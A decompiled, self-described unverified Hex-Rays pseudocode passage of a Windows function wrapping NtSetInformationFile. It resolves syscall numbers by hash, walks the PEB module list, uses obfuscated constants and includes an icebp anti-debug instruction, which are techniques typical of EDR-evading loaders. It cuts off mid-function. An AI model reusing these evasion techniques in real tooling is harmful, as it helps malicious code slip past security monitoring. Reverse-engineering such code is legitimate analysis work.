// C / Hex-Rays export / saved IDB / unverified pseudocode.
__int64 __fastcall Exens_File_NtSetInformationFile_0(__int64 a1, __int64 a2, __int64 a3, char a4)
{
  __int64 v5; // rax
  __int64 v6; // rcx
  __int64 v7; // r14
  bool v8; // di
  __int64 v9; // rax
  __int64 v10; // rsi
  __int128 v11; // xmm1
  void **v12; // r14
  __int64 v13; // rdx
  __int64 v14; // rcx
  int v15; // r8d
  __int64 v16; // rdi
  unsigned __int64 v17; // rax
  unsigned __int64 v18; // rax
  __int64 v19; // rcx
  __int64 v20; // r15
  __int64 v21; // rax
  unsigned __int64 v22; // rcx
  _BYTE *v23; // r14
  _BYTE *v24; // rcx
  wchar_t *v25; // r15
  __int64 v26; // r13
  __int128 v27; // xmm0
  __int64 v28; // rcx
  void (__fastcall ***v29)(void *, __int64); // rcx
  __int64 v30; // rcx
  __int64 v31; // rcx
  void *v32; // rcx
  __int64 v33; // r14
  __int64 VirtualMemory_1; // rax
  __int64 v35; // r14
  __int128 *v36; // rdx
  int v37; // ebx
  __int64 v38; // rax
  char v39; // r12
  unsigned int v40; // ebx
  char v41; // cl
  unsigned int v42; // r13d
  unsigned int v43; // r14d
  unsigned int v44; // eax
  int v45; // edi
  int v46; // r15d
  __int64 v47; // rdi
  char v48; // cl
  int v49; // ebx
  unsigned int v50; // edi
  int v51; // esi
  _DWORD *v52; // rax
  int v53; // edi
  unsigned int v54; // r8d
  __int64 v55; // r9
  __int64 v56; // rax
  unsigned __int64 UInt32; // rcx
  __int64 v58; // r14
  __int64 v59; // r12
  int v60; // eax
  unsigned int *v61; // r13
  unsigned __int64 v62; // rdi
  __int64 (__fastcall **v63)(unsigned __int64, _BYTE *, __int64, __int64, __int64); // rax
  __int64 v64; // rbx
  unsigned __int64 v65; // rcx
  unsigned int v66; // edi
  int v67; // ebx
  __int64 *v68; // rbx
  unsigned __int64 v69; // rax
  __int64 v70; // rcx
  __int128 v71; // xmm1
  __int64 v72; // rax
  __int128 v73; // xmm1
  __int64 v74; // rcx
  void *v75; // rcx
  __int64 v76; // rcx
  void (__fastcall ***v77)(void *, __int64); // rcx
  __int64 v78; // rcx
  PPEB_LDR_DATA Ldr; // rdi
  struct _LIST_ENTRY *Flink; // rsi
  __int128 *v82; // rsi
  __int64 v83; // r14
  __int64 v84; // r12
  unsigned __int64 v85; // r13
  __int64 v86; // rbx
  __int128 *v87; // r8
  unsigned __int64 v88; // rax
  __int64 v89; // rcx
  __int64 v90; // rdx
  __int64 v91; // r8
  unsigned __int64 v92; // rax
  __int64 v93; // rcx
  __int64 v94; // rdx
  __int64 v95; // r8
  __int16 v96; // r14
  __int128 *v97; // rbx
  __int64 v98; // rsi
  __int128 *v99; // rcx
  __int64 v100; // rcx
  __int64 v101; // rcx
  __int64 v102; // r14
  __int128 *v103; // rbx
  __int128 *v104; // r12
  __int128 *v105; // rdi
  unsigned __int64 v106; // rax
  __int128 *v107; // rdx
  __int64 v108; // r9
  unsigned int v109; // r10d
  unsigned int v110; // r8d
  int v111; // r10d
  int v112; // edi
  unsigned __int64 v113; // rax
  __int64 v114; // rcx
  __int64 v115; // rdx
  __int64 v116; // r8
  unsigned __int64 v117; // rax
  __int64 v118; // rcx
  __int64 v119; // rdx
  __int64 v120; // r8
  __int128 *v121; // rdi
  __int64 v122; // rcx
  __int64 v123; // r8
  __int64 v124; // rcx
  __int128 *v125; // rdi
  char *v126; // r12
  __int64 v127; // rax
  bool v128; // cl
  __int64 v129; // rax
  __int64 v130; // rcx
  __int64 v131; // rcx
  __int64 v132; // rax
  __int64 v133; // rcx
  __int128 *v134; // r12
  __int128 *v135; // rbx
  __int64 v136; // rdi
  __int64 v137; // rsi
  unsigned int v138; // r9d
  __int64 v139; // r10
  unsigned int v140; // r11d
  unsigned int v141; // r9d
  int v142; // r11d
  bool v143; // cc
  __int64 v144; // rcx
  __int64 v145; // rcx
  __int128 *v146; // rbx
  __int64 v147; // rsi
  __int64 v148; // rax
  char v149; // di
  __int64 v150; // rax
  __int64 *v151; // rdi
  __int64 v152; // r14
  __int64 v153; // rsi
  __int64 *v154; // rbx
  __int64 v155; // rax
  __int64 v156; // rdi
  __int64 v157; // rax
  __int64 v158; // rax
  int v159; // ecx
  __int64 v160; // rcx
  __int64 v161; // rsi
  _QWORD *v162; // r12
  __int64 v163; // rax
  __int128 v164; // xmm0
  __int128 v165; // xmm1
  void (__fastcall ***v166)(_QWORD, __int64); // rcx
  char v167; // si
  char v168; // al
  __int64 v169; // rax
  _QWORD *v170; // r12
  _QWORD *v171; // r15
  _QWORD *v172; // rsi
  __int64 v173; // rax
  int v174; // r8d
  unsigned int v175; // ecx
  unsigned __int64 v176; // rdx
  unsigned int v177; // ecx
  __int64 v178; // rax
  __int128 v179; // xmm0
  __int128 v180; // xmm1
  __int64 v181; // rax
  void (__fastcall ***v182)(void *, __int64); // rdi
  __int64 *v183; // [rsp+528h] [rbp-60h]
  __int64 v184[3]; // [rsp+538h] [rbp-50h] BYREF
  __int128 v185; // [rsp+550h] [rbp-38h]
  __int64 v186; // [rsp+578h] [rbp-10h]
  char v187; // [rsp+5E0h] [rbp+58h]
  __int128 v188; // [rsp+5E8h] [rbp+60h]
  __int128 v189; // [rsp+5F8h] [rbp+70h]
  __int128 v190; // [rsp+608h] [rbp+80h]
  __int128 v191; // [rsp+618h] [rbp+90h]
  __int128 v192; // [rsp+628h] [rbp+A0h]
  __int128 v193; // [rsp+638h] [rbp+B0h]
  __int128 v194; // [rsp+648h] [rbp+C0h]
  _BYTE v195[144]; // [rsp+658h] [rbp+D0h] BYREF
  void (__fastcall ***v196)(void *, __int64); // [rsp+6F8h] [rbp+170h] BYREF
  __int128 v197; // [rsp+700h] [rbp+178h]
  __int128 v198; // [rsp+710h] [rbp+188h]
  __int128 v199; // [rsp+720h] [rbp+198h]
  __int128 v200; // [rsp+730h] [rbp+1A8h]
  __int128 v201; // [rsp+740h] [rbp+1B8h]
  __int128 v202; // [rsp+750h] [rbp+1C8h]
  unsigned __int16 v203; // [rsp+760h] [rbp+1D8h]
  int v204; // [rsp+762h] [rbp+1DAh]
  __int16 v205; // [rsp+766h] [rbp+1DEh]
  __int64 v206; // [rsp+768h] [rbp+1E0h]
  __int128 v207; // [rsp+770h] [rbp+1E8h]
  __int128 v208; // [rsp+780h] [rbp+1F8h]
  __int128 v209; // [rsp+790h] [rbp+208h]
  unsigned __int8 v210; // [rsp+7A0h] [rbp+218h]
  _DWORD v211[3]; // [rsp+7A1h] [rbp+219h]
  __int64 v212; // [rsp+7B0h] [rbp+228h]
  unsigned __int8 v213; // [rsp+850h] [rbp+2C8h]
  unsigned int v214; // [rsp+858h] [rbp+2D0h]
  void (__fastcall ***v215)(void *, __int64); // [rsp+860h] [rbp+2D8h]
  __int128 v216; // [rsp+868h] [rbp+2E0h] BYREF
  __int128 v217; // [rsp+878h] [rbp+2F0h]
  char v218; // [rsp+888h] [rbp+300h]
  __int128 v219; // [rsp+898h] [rbp+310h] BYREF
  __int128 v220; // [rsp+8A8h] [rbp+320h]
  char v221; // [rsp+8B8h] [rbp+330h]
  __int128 v222; // [rsp+930h] [rbp+3A8h] BYREF
  __int128 v223; // [rsp+940h] [rbp+3B8h]
  char v224; // [rsp+950h] [rbp+3C8h]
  __int128 v225; // [rsp+958h] [rbp+3D0h] BYREF
  __int128 v226; // [rsp+968h] [rbp+3E0h]
  __int128 v227; // [rsp+978h] [rbp+3F0h] BYREF
  __int128 v228; // [rsp+988h] [rbp+400h]
  _BYTE v229[48]; // [rsp+998h] [rbp+410h] BYREF
  __int128 v230; // [rsp+9C8h] [rbp+440h]
  char v231; // [rsp+A40h] [rbp+4B8h]
  LIST_ENTRY *p_InMemoryOrderModuleList; // [rsp+A50h] [rbp+4C8h]
  char v233[160]; // [rsp+A58h] [rbp+4D0h] BYREF
  unsigned int v234[4]; // [rsp+AF8h] [rbp+570h] BYREF
  void *v235; // [rsp+B08h] [rbp+580h] BYREF
  __int128 v236; // [rsp+B10h] [rbp+588h] BYREF
  __int128 v237; // [rsp+B20h] [rbp+598h]
  __int128 v238; // [rsp+B30h] [rbp+5A8h]
  __int128 v239; // [rsp+B40h] [rbp+5B8h]
  __int128 v240; // [rsp+B50h] [rbp+5C8h]
  __int128 v241; // [rsp+B60h] [rbp+5D8h]
  __int16 v242; // [rsp+B70h] [rbp+5E8h]
  int v243; // [rsp+B72h] [rbp+5EAh]
  __int16 v244; // [rsp+B76h] [rbp+5EEh]
  __int64 v245; // [rsp+B78h] [rbp+5F0h]
  __int128 v246; // [rsp+B80h] [rbp+5F8h]
  __int128 v247; // [rsp+B90h] [rbp+608h]
  __int128 v248; // [rsp+BA0h] [rbp+618h]
  char v249; // [rsp+BB0h] [rbp+628h]
  _BYTE v250[7]; // [rsp+BB1h] [rbp+629h]
  char v251; // [rsp+BB8h] [rbp+630h]
  __int64 v252; // [rsp+BC0h] [rbp+638h]
  __int64 v253; // [rsp+BC8h] [rbp+640h]
  __int64 v254; // [rsp+BD0h] [rbp+648h]
  __int64 v255; // [rsp+BD8h] [rbp+650h]
  __int64 v256; // [rsp+BE0h] [rbp+658h]
  __int64 v257; // [rsp+BE8h] [rbp+660h]
  __int64 v258; // [rsp+BF0h] [rbp+668h]
  __int64 v259; // [rsp+BF8h] [rbp+670h]
  __int64 v260; // [rsp+C00h] [rbp+678h]
  __int128 v261; // [rsp+C08h] [rbp+680h] BYREF
  __int128 v262; // [rsp+C18h] [rbp+690h]
  __int128 v263; // [rsp+C28h] [rbp+6A0h] BYREF
  __int64 v264; // [rsp+C38h] [rbp+6B0h]
  unsigned __int64 v265; // [rsp+C40h] [rbp+6B8h]
  __int64 v266; // [rsp+C48h] [rbp+6C0h] BYREF
  __int64 v267; // [rsp+C50h] [rbp+6C8h]
  __int64 v268; // [rsp+C58h] [rbp+6D0h]
  unsigned __int64 v269; // [rsp+C60h] [rbp+6D8h]
  char v270; // [rsp+C68h] [rbp+6E0h]
  __int64 v271; // [rsp+C70h] [rbp+6E8h] BYREF
  __int64 v272; // [rsp+C78h] [rbp+6F0h]
  __int64 v273; // [rsp+C80h] [rbp+6F8h]
  unsigned __int64 v274; // [rsp+C88h] [rbp+700h]
  char v275; // [rsp+C90h] [rbp+708h]
  __int64 v276; // [rsp+C98h] [rbp+710h]
  __int64 v277; // [rsp+CA0h] [rbp+718h]
  __int64 v278; // [rsp+CA8h] [rbp+720h]
  __int64 v279; // [rsp+CB0h] [rbp+728h]
  __int128 v280; // [rsp+CB8h] [rbp+730h] BYREF
  __int128 v281; // [rsp+CC8h] [rbp+740h]
  char v282; // [rsp+CD8h] [rbp+750h]
  __int64 v283; // [rsp+CE8h] [rbp+760h]
  __int64 v284; // [rsp+CF0h] [rbp+768h]
  __int64 v285; // [rsp+CF8h] [rbp+770h]
  __int64 v286; // [rsp+D00h] [rbp+778h]
  __int64 v287; // [rsp+D08h] [rbp+780h]
  _BYTE v288[7]; // [rsp+D10h] [rbp+788h]
  _BYTE v289[7]; // [rsp+D18h] [rbp+790h]
  int v290; // [rsp+D20h] [rbp+798h]
  __int16 v291; // [rsp+D24h] [rbp+79Ch]
  __int64 v292; // [rsp+D28h] [rbp+7A0h]
  int v293; // [rsp+D34h] [rbp+7ACh]
  __int16 v294; // [rsp+D38h] [rbp+7B0h]
  __int16 v295; // [rsp+D3Ah] [rbp+7B2h]
  unsigned __int8 v296; // [rsp+D3Dh] [rbp+7B5h]
  char v297; // [rsp+D3Eh] [rbp+7B6h]
  unsigned __int8 v298; // [rsp+D3Fh] [rbp+7B7h]
  __int64 v299; // [rsp+D40h] [rbp+7B8h]

  v299 = -2i64;
  v252 = a3;
  v286 = a2;
  v283 = a1;
  v5 = *(_QWORD *)(a1 + 8);
  if ( !v5 )
  {
    v7 = sub_7FF61F55F470(32i64);
    *(_QWORD *)(v7 + 8) = 0x100000001i64;
    *(_QWORD *)v7 = &unk_7FF61F98BA30;
    *(_QWORD *)(v7 + 16) = sub_7FF61F28A2E0;
    *(_QWORD *)(v7 + 24) = 0i64;
    v8 = 0;
    if ( _InterlockedDecrement((volatile signed __int32 *)(v7 + 8)) )
      goto LABEL_9;
LABEL_7:
    (**(void (__fastcall ***)(__int64))v7)(v7);
    if ( !_InterlockedDecrement((volatile signed __int32 *)(v7 + 12)) )
      (*(void (__fastcall **)(__int64))(*(_QWORD *)v7 + 8i64))(v7);
LABEL_9:
    if ( !v8 )
    {
LABEL_10:
      memset(&v229[8], 0, 24);
      *(_QWORD *)v229 = &loc_7FF61F98AAB0;
      v9 = sub_7FF61F55F470(32i64);
      *(_BYTE *)(v9 + 8) = 18;
      *(_DWORD *)(v9 + 16) = -602725983;
      *(_WORD *)(v9 + 20) = 59;
      *(_QWORD *)v9 = &loc_7FF61F98AAB8;
      *(_DWORD *)(v9 + 24) = -1073741816;
      *(_QWORD *)&v229[32] = v9;
      v196 = (void (__fastcall ***)(void *, __int64))v9;
      sub_7FF61F225570(&v229[8], 0i64, &v196);
      v10 = v286;
      if ( v196 )
        (**v196)(v196, 1i64);
      v11 = *(_OWORD *)&v229[24];
      *(_OWORD *)(v10 + 8) = *(_OWORD *)&v229[8];
      *(_OWORD *)(v10 + 24) = v11;
      *(_QWORD *)v10 = &loc_7FF61F98AAB0;
      *(_BYTE *)(v10 + 40) = 0;
      return v10;
    }
    goto LABEL_14;
  }
  v6 = *(_QWORD *)(v5 + 40);
  if ( v6 )
  {
    _InterlockedIncrement((volatile signed __int32 *)(v6 + 8));
    v7 = *(_QWORD *)(v5 + 40);
    v8 = *(_QWORD *)(v5 + 32) != 0i64;
    if ( !v7 || _InterlockedDecrement((volatile signed __int32 *)(v7 + 8)) )
      goto LABEL_9;
    goto LABEL_7;
  }
  if ( !*(_QWORD *)(v5 + 32) )
    goto LABEL_10;
LABEL_14:
  sub_7FF61F220920(&v235, v252);
  sub_7FF61F44F9B0(v283, v195);
  sub_7FF61F44FA90(v195, v184);
  v12 = (void **)&v196;
  sub_7FF61F44F220(&v196, v184, &v235);
  memset(v229, 0, 32);
  v16 = *((_QWORD *)&v197 + 1);
  if ( (unsigned __int64)v198 >= 8 )
    v12 = (void **)v196;
  if ( *((_QWORD *)&v197 + 1) >= 0x7FFFFFFFFFFFFFFFui64 )
    sub_7FF61F21EF20(v14);
  if ( *((_QWORD *)&v197 + 1) <= 7ui64 )
  {
    *(_QWORD *)&v229[16] = *((_QWORD *)&v197 + 1);
    *(_QWORD *)&v229[24] = 7i64;
    *(_OWORD *)v229 = *(_OWORD *)v12;
    v17 = 7i64;
    goto LABEL_27;
  }
  v18 = *((_QWORD *)&v197 + 1) | 7i64;
  v19 = 0x7FFFFFFFFFFFFFFEi64;
  if ( (*((_QWORD *)&v197 + 1) | 7ui64) > 0x7FFFFFFFFFFFFFFEi64 )
    goto LABEL_333;
  v20 = 10i64;
  if ( v18 >= 0xB )
    v20 = *((_QWORD *)&v197 + 1) | 7i64;
  v19 = 2 * v20;
  if ( v18 < 0x7FF )
  {
    v22 = sub_7FF61F55F470(v19 + 2);
    goto LABEL_26;
  }
  v13 = 0x7FFFFFFFFFFFFFECi64;
  if ( v18 >= 0x7FFFFFFFFFFFFFECi64 )
LABEL_333:
    sub_7FF61F21EF40(v19, v13);
  v21 = sub_7FF61F55F470(v19 + 41);
  v22 = (v21 + 39) & 0xFFFFFFFFFFFFFFE0ui64;
  *(_QWORD *)(v22 - 8) = v21;
LABEL_26:
  *(_QWORD *)v229 = v22;
  *(_QWORD *)&v229[16] = v16;
  *(_QWORD *)&v229[24] = v20;
  sub_7FF61F871010(v22, v12, 2 * v16 + 2);
  v17 = *(_QWORD *)&v229[24];
  v16 = *(_QWORD *)&v229[16];
LABEL_27:
  if ( v17 - v16 >= 4 )
  {
    *(_QWORD *)&v229[16] = v16 + 4;
    v24 = *(_BYTE **)v229;
    v23 = v229;
    v25 = (wchar_t *)v229;
    if ( v17 >= 8 )
      v25 = *(wchar_t **)v229;
    v26 = 4i64;
    if ( v25 < L"" && &v25[v16] >= L"\\??\\" )
    {
      if ( v25 <= L"\\??\\" )
        v26 = 0i64;
      else
        v26 = v25 - L"\\??\\";
    }
    if ( v17 < 8 )
      v24 = v229;
    sub_7FF61F871010(v24 + 8, v25, 2 * v16 + 2);
    sub_7FF61F871010(v25, L"\\??\\", 2 * v26);
    sub_7FF61F871010(&v25[v26], &asc_7FF61F994900[v26 + 4], 8 - 2 * v26);
  }
  else
  {
    v23 = (_BYTE *)sub_7FF61F28D580((unsigned int)v229, 4, v15, 0, (__int64)L"\\??\\", 4i64);
  }
  v27 = *(_OWORD *)v23;
  v226 = *((_OWORD *)v23 + 1);
  v225 = v27;
  *((_QWORD *)v23 + 2) = 0i64;
  *((_QWORD *)v23 + 3) = 7i64;
  *(_WORD *)v23 = 0;
  if ( *(_QWORD *)&v229[24] >= 8ui64 )
  {
    v28 = *(_QWORD *)v229;
    if ( (unsigned __int64)(2i64 * *(_QWORD *)&v229[24] + 2) >= 0x1000 )
    {
      if ( (unsigned __int64)(*(_QWORD *)v229 - 8i64 - *(_QWORD *)(*(_QWORD *)v229 - 8i64)) >= 0x20 )
        sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
      v28 = *(_QWORD *)(*(_QWORD *)v229 - 8i64);
    }
    sub_7FF61F55F4AC(v28);
  }
  *(_QWORD *)&v229[16] = 0i64;
  *(_QWORD *)&v229[24] = 7i64;
  *(_WORD *)v229 = 0;
  if ( (unsigned __int64)v198 >= 8 )
  {
    v29 = v196;
    if ( (unsigned __int64)(2 * v198 + 2) >= 0x1000 )
    {
      if ( (unsigned __int64)((char *)(v196 - 1) - (char *)*(v196 - 1)) >= 0x20 )
        sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
      v29 = (void (__fastcall ***)(void *, __int64))*(v196 - 1);
    }
    sub_7FF61F55F4AC(v29);
  }
  *((_QWORD *)&v197 + 1) = 0i64;
  *(_QWORD *)&v198 = 7i64;
  LOWORD(v196) = 0;
  if ( (unsigned __int64)v185 >= 8 )
  {
    v30 = v184[0];
    if ( (unsigned __int64)(2 * v185 + 2) >= 0x1000 )
    {
      if ( (unsigned __int64)(v184[0] - 8 - *(_QWORD *)(v184[0] - 8)) >= 0x20 )
        sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
      v30 = *(_QWORD *)(v184[0] - 8);
    }
    sub_7FF61F55F4AC(v30);
  }
  v184[2] = 0i64;
  *(_QWORD *)&v185 = 7i64;
  LOWORD(v184[0]) = 0;
  if ( *(_QWORD *)&v195[24] >= 8ui64 )
  {
    v31 = *(_QWORD *)v195;
    if ( (unsigned __int64)(2i64 * *(_QWORD *)&v195[24] + 2) >= 0x1000 )
    {
      if ( (unsigned __int64)(*(_QWORD *)v195 - 8i64 - *(_QWORD *)(*(_QWORD *)v195 - 8i64)) >= 0x20 )
        sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
      v31 = *(_QWORD *)(*(_QWORD *)v195 - 8i64);
    }
    sub_7FF61F55F4AC(v31);
  }
  if ( (unsigned __int64)v237 >= 8 )
  {
    v32 = v235;
    if ( (unsigned __int64)(2 * v237 + 2) >= 0x1000 )
    {
      if ( (unsigned __int64)v235 - *((_QWORD *)v235 - 1) - 8 >= 0x20 )
        sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
      v32 = (void *)*((_QWORD *)v235 - 1);
    }
    sub_7FF61F55F4AC(v32);
  }
  v33 = v226;
  v253 = 2 * v226 + 24;
  VirtualMemory_1 = j_Exens_Mem_NtAllocateVirtualMemory_1(0i64, v253, 4096i64, 4i64);
  if ( !VirtualMemory_1 )
  {
    v37 = *(_DWORD *)(*((_QWORD *)NtCurrentTeb()->ThreadLocalStoragePointer + (unsigned int)TlsIndex) + 8i64);
    memset(&v229[8], 0, 24);
    *(_QWORD *)v229 = &loc_7FF61F98AAB0;
    v38 = sub_7FF61F55F470(32i64);
    *(_BYTE *)(v38 + 8) = 18;
    *(_DWORD *)(v38 + 16) = -602725983;
    *(_WORD *)(v38 + 20) = 72;
    *(_QWORD *)v38 = &loc_7FF61F98AAB8;
    *(_DWORD *)(v38 + 24) = v37;
    *(_QWORD *)&v229[32] = v38;
    v196 = (void (__fastcall ***)(void *, __int64))v38;
    sub_7FF61F225570(&v229[8], 0i64, &v196);
    goto LABEL_112;
  }
  v35 = 2 * v33;
  *(_BYTE *)VirtualMemory_1 = a4;
  *(_QWORD *)(VirtualMemory_1 + 8) = 0i64;
  *(_DWORD *)(VirtualMemory_1 + 16) = v35;
  v277 = VirtualMemory_1;
  if ( *((_QWORD *)&v226 + 1) < 8ui64 )
    v36 = &v225;
  else
    v36 = (__int128 *)v225;
  sub_7FF61F871010(VirtualMemory_1 + 20, v36, v35);
  v39 = BYTE4(g_SSN_NtSetInformationFile);
  if ( BYTE4(g_SSN_NtSetInformationFile) == 1 )
  {
    v40 = g_SSN_NtSetInformationFile;
    v41 = 881901815 * *(_DWORD *)off_7FF61FA4CE60(0x680704389F1633A0i64, 0xD9D33F7603B6DAC9ui64, v229) % 0x1Fu;
    v42 = (1604769082 << v41) | (0x2FD36A9Du >> ~v41);
    v43 = v42 ^ (-1274520715 * *(_DWORD *)off_7FF61FA4CE68(0xEAFD62509360F451ui64, 0x69511B1A5FD72853i64, v229));
    v44 = v43 % 0xA - 7;
    if ( v43 % 0xA < 7 )
      v44 = v43 % 0xA + 3;
    v45 = (*((__int64 (__fastcall **)(_QWORD, _QWORD, _BYTE *))&unk_7FF61FA4CAD8 + v44 + 101))(v40, v43, v229);
    v46 = (((v43 ^ v45) + v42 + 1242437159) ^ (-1609815761 - v42))
        + v42
        + 2087683619 * *(_DWORD *)off_7FF61FA4CE68(0xCC292180F40F7F52ui64, 0x5BF11B0A66A5E84Bi64, v229);
    if ( !v46 )
      goto LABEL_73;
LABEL_76:
    if ( !v39 )
    {
      v48 = 881901815 * *(_DWORD *)off_7FF61FA4CE60(0x680704389F1633A0i64, 0xD9D33F7603B6DAC9ui64, v229) % 0x1Fu;
      v49 = 1604769082 << v48;
      v50 = 0x2FD36A9Du >> ~v48;
      v51 = *(_DWORD *)off_7FF61FA4CE68(0xCC292180F40F7F52ui64, 0x5BF11B0A66A5E84Bi64, v229);
      v52 = (_DWORD *)off_7FF61FA4CE68(0xEAFD62509360F451ui64, 0x69511B1A5FD72853i64, v229);
      v53 = v49 | v50;
      v54 = (v53 ^ (unsigned int)(-1274520715 * *v52)) % 0xA;
      v55 = 101i64;
      if ( v54 != 9 )
        v55 = v54 + 102;
      g_SSN_NtSetInformationFile = (unsigned int)qword_7FF61FA4C638[v55](
                                                   v53 ^ (-1274520715 * *v52) ^ (((-2087683619 * v51 + v46 - v53) ^ (unsigned int)(-1609815761 - v53))
                                                                               - v53
                                                                               - 1242437159),
                                                   v53 ^ (unsigned int)(-1274520715 * *v52),
                                                   v229) | 0x100000000i64;
    }
    v47 = 0i64;
    goto LABEL_81;
  }
  v46 = Exens_ResolveSSNByHash_Thunk(793603210, 1809739338);
  if ( v46 )
    goto LABEL_76;
LABEL_73:
  if ( qword_7FF61FA5C7A0 )
  {
    v47 = qword_7FF61FA5C7A0 ^ 0x57B13D1AE8C91977i64;
    v46 = 0;
    goto LABEL_81;
  }
  Ldr = NtCurrentPeb()->Ldr;
  Flink = Ldr->InMemoryOrderModuleList.Flink;
  sub_7FF61F871010(v195, &Flink[-1], 152i64);
  sub_7FF61F871010(&v219, &Ldr->InLoadOrderModuleList, 152i64);
  *(_QWORD *)&v229[8] = Flink;
  v82 = &v219;
  sub_7FF61F871010(&v229[16], v195, 152i64);
  v231 = 1;
  p_InMemoryOrderModuleList = &Ldr->InMemoryOrderModuleList;
  sub_7FF61F871010(v233, &v219, 152i64);
  v233[152] = 1;
  v234[0] = 0;
  sub_7FF62034E4A0(0i64, v234, 0i64);
  __asm { icebp }
  sub_7FF61F871010(&v196, v229, 352i64);
  v214 = v234[0];
  v215 = v196;
  v278 = *((_QWORD *)&v197 + 1);
  v83 = v197;
  v285 = *((_QWORD *)&v198 + 1);
  v279 = v198;
  *(_OWORD *)v229 = v199;
  *(_OWORD *)&v229[16] = v200;
  *(_OWORD *)&v229[32] = v201;
  v230 = v202;
  LODWORD(v84) = v203;
  v293 = v204;
  v294 = v205;
  v287 = v206;
  *(_OWORD *)&v195[32] = v209;
  *(_OWORD *)&v195[16] = v208;
  *(_OWORD *)v195 = v207;
  v85 = v210;
  *(_DWORD *)&v288[3] = *(_DWORD *)((char *)v211 + 3);
  *(_DWORD *)v288 = v211[0];
  v86 = v212;
  v87 = (__int128 *)v213;
  v296 = v213;
LABEL_143:
  v297 = (unsigned __int8)v87 & (v83 != v86);
  v254 = (unsigned __int16)v84;
  v284 = (unsigned __int16)v84 >> 1;
  v260 = (unsigned __int16)v84 & 0xFFFE;
  LODWORD(v292) = v84;
  v276 = v83;
  while ( 1 )
  {
    if ( (v85 & 1) != 0 )
    {
      if ( v83 == v86 )
        goto LABEL_257;
      v224 = 0;
      v221 = 0;
      if ( (unsigned __int16)v84 >= 2u )
      {
        v280 = 0i64;
        *(_QWORD *)&v281 = 0i64;
        *((_QWORD *)&v281 + 1) = 7i64;
        if ( (unsigned __int16)v84 <= 0xFu )
        {
          v298 = v85;
          v96 = v84;
          v84 = v86;
          v97 = v82;
          v98 = v284;
          *(_QWORD *)&v281 = v284;
          sub_7FF61F8716B0(&v280, 0i64);
          *((_WORD *)&v280 + v98) = 0;
          v82 = v97;
          v86 = v84;
          LOWORD(v84) = v96;
          v85 = v298;
        }
        else
        {
          sub_7FF61F220190((unsigned int)&v280, v284, (_DWORD)v87, v284, 0);
        }
        v99 = &v280;
        if ( *((_QWORD *)&v281 + 1) >= 8ui64 )
          v99 = (__int128 *)v280;
        sub_7FF61F871010(v99, v287, v254);
        v90 = *((_QWORD *)&v280 + 1);
        v91 = v280;
        v88 = *((_QWORD *)&v281 + 1);
        v89 = v281;
      }
      else
      {
        v88 = 7i64;
        v89 = 0i64;
        v90 = 0i64;
        v91 = 0i64;
      }
      v271 = v91;
      v272 = v90;
      v273 = v89;
      v274 = v88;
      v275 = 1;
      sub_7FF61F24DE70(v82, &v271);
      if ( v275 == 1 && v274 >= 8 )
      {
        v100 = v271;
        if ( 2 * v274 + 2 >= 0x1000 )
        {
          if ( (unsigned __int64)(v271 - 8 - *(_QWORD *)(v271 - 8)) >= 0x20 )
            sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
          v100 = *(_QWORD *)(v271 - 8);
        }
        sub_7FF61F55F4AC(v100);
      }
      v94 = *((_QWORD *)&v219 + 1);
      v95 = v219;
      v92 = *((_QWORD *)&v220 + 1);
      v93 = v220;
    }
    else
    {
      if ( !v297 )
      {
LABEL_257:
        v149 = 1;
        goto LABEL_259;
      }
      v224 = 0;
      v92 = 7i64;
      v93 = 0i64;
      v94 = 0i64;
      v95 = 0i64;
    }
    v266 = v95;
    v267 = v94;
    v268 = v93;
    v269 = v92;
    v270 = 1;
    sub_7FF61F24DE70(&v222, &v266);
    if ( v270 == 1 && v269 >= 8 )
    {
      v101 = v266;
      if ( 2 * v269 + 2 >= 0x1000 )
      {
        if ( (unsigned __int64)(v266 - 8 - *(_QWORD *)(v266 - 8)) >= 0x20 )
          sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
        v101 = *(_QWORD *)(v266 - 8);
      }
      sub_7FF61F55F4AC(v101);
    }
    v102 = v86;
    v262 = v223;
    v261 = v222;
    v103 = &v261;
    if ( *((_QWORD *)&v223 + 1) >= 8ui64 )
      v103 = (__int128 *)v261;
    if ( (_QWORD)v223 )
    {
      v104 = (__int128 *)((char *)v103 + 2 * v223);
      v105 = v103;
      do
      {
        *(_WORD *)v105 = sub_7FF61F842EE4(*(unsigned __int16 *)v103);
        v103 = (__int128 *)((char *)v103 + 2);
        v105 = (__int128 *)((char *)v105 + 2);
      }
      while ( v103 != v104 );
      LOWORD(v84) = v292;
      if ( (_QWORD)v262 )
      {
        v106 = *((_QWORD *)&v262 + 1);
        v107 = &v261;
        if ( *((_QWORD *)&v262 + 1) >= 8ui64 )
          v107 = (__int128 *)v261;
        LODWORD(v87) = -1;
        v108 = 0i64;
        do
        {
          v109 = *((unsigned __int16 *)v107 + v108);
          v110 = dword_7FF61F99490C[(unsigned __int8)(v109 ^ (unsigned __int8)v87)] ^ ((unsigned int)v87 >> 8) ^ 0xFEA1C0DE;
          v111 = dword_7FF61F99490C[(v109 >> 8) ^ (unsigned __int8)v110] ^ (v110 >> 8);
          v87 = (__int128 *)(v111 ^ 0xFEA1C0DE);
          ++v108;
        }
        while ( (_QWORD)v262 != v108 );
        if ( v111 == 656884054 )
        {
          v191 = v230;
          v190 = *(_OWORD *)&v229[32];
          v189 = *(_OWORD *)&v229[16];
          v188 = *(_OWORD *)v229;
          v290 = v293;
          v291 = v294;
          v192 = *(_OWORD *)v195;
          v193 = *(_OWORD *)&v195[16];
          v194 = *(_OWORD *)&v195[32];
          *(_DWORD *)&v289[3] = *(_DWORD *)&v288[3];
          *(_DWORD *)v289 = *(_DWORD *)v288;
          v112 = 1;
          v256 = v285;
          v257 = v279;
          v258 = v278;
          v259 = v276;
          v295 = v292;
          v255 = v287;
          v86 = v102;
          goto LABEL_247;
        }
      }
    }
    v282 = 0;
    v224 = 0;
    if ( (v85 & 1) == 0 )
    {
      v117 = 7i64;
      v118 = 0i64;
      v119 = 0i64;
      v120 = 0i64;
      v86 = v102;
      goto LABEL_196;
    }
    v221 = 0;
    if ( (unsigned __int16)v84 < 2u )
    {
      v113 = 7i64;
      v114 = 0i64;
      v115 = 0i64;
      v116 = 0i64;
      v86 = v102;
